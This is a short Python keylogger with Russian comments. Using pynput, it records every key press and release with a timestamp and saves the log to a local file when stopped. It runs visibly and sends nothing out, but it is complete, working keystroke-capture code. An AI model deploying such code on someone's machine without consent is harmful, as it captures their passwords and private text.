from pynput import keyboard
from datetime import datetime

# Глобальные переменные
log = []                 # Список строк для записи в лог
start_time = None        # Время запуска программы
filename = None          # Имя файла для сохранения лога
listener = None          # Объект Listener


def create_filename():
    """
    Создаёт имя файла на основе времени запуска программы.
    Возвращает строку с именем файла.
    """
    global start_time
    start_time = datetime.now()
    # Формат имени: log_ГГГГММДД_ЧЧММСС.txt
    return f"log_{start_time.strftime('%Y%m%d_%H%M%S')}.txt"


def keywrite(key, event_type):
    """
    Записывает событие нажатия или отпускания клавиши в лог.
    event_type: 'down' или 'release'
    """
    timestamp = datetime.now().strftime('%d.%m.%Y %H:%M:%S')

    # Определяем строковое представление клавиши
    if isinstance(key, keyboard.KeyCode):
        # Обычные символы (буквы, цифры, знаки)
        if key.char is not None:
            key_str = key.char
        else:
            key_str = str(key)
    elif isinstance(key, keyboard.Key):
        # Специальные клавиши (enter, space, shift и т.д.)
        key_str = key.name
    else:
        key_str = str(key)

    # Добавляем запись в лог
    log.append(f"{timestamp} {event_type} '{key_str}'")


def on_press(key):
    """Обработчик нажатия клавиши."""
    keywrite(key, 'down')


def on_release(key):
    """Обработчик отпускания клавиши."""
    keywrite(key, 'release')


def report(filename):
    """
    Записывает накопленный лог в файл.
    Добавляет строки о времени запуска и остановки программы.
    """
    with open(filename, 'w', encoding='utf-8') as f:
        # Время запуска
        f.write(f"Program start at {start_time.strftime('%d.%m.%Y %H:%M:%S')}\n")
        # Все события нажатий/отпусканий
        for line in log:
            f.write(line + '\n')
        # Время остановки
        stop_time = datetime.now()
        f.write(f"Program stop at {stop_time.strftime('%d.%m.%Y %H:%M:%S')}\n")


def keyloggerstart():
    """
    Запускает кейлоггер.
    Останавливается по нажатию Ctrl+C.
    """
    global filename, listener

    # Создаём имя файла и запоминаем время запуска
    filename = create_filename()

    # Создаём и запускаем слушатель клавиатуры
    listener = keyboard.Listener(on_press=on_press, on_release=on_release)
    listener.start()

    try:
        # Ожидаем завершения работы слушателя (блокирующий вызов)
        listener.join()
    except KeyboardInterrupt:
        # По Ctrl+C корректно останавливаем слушатель
        pass
    finally:
        listener.stop()
        # Сохраняем лог в файл
        report(filename)
        print(f"Лог сохранён в файл: {filename}")


if __name__ == "__main__":
    keyloggerstart()
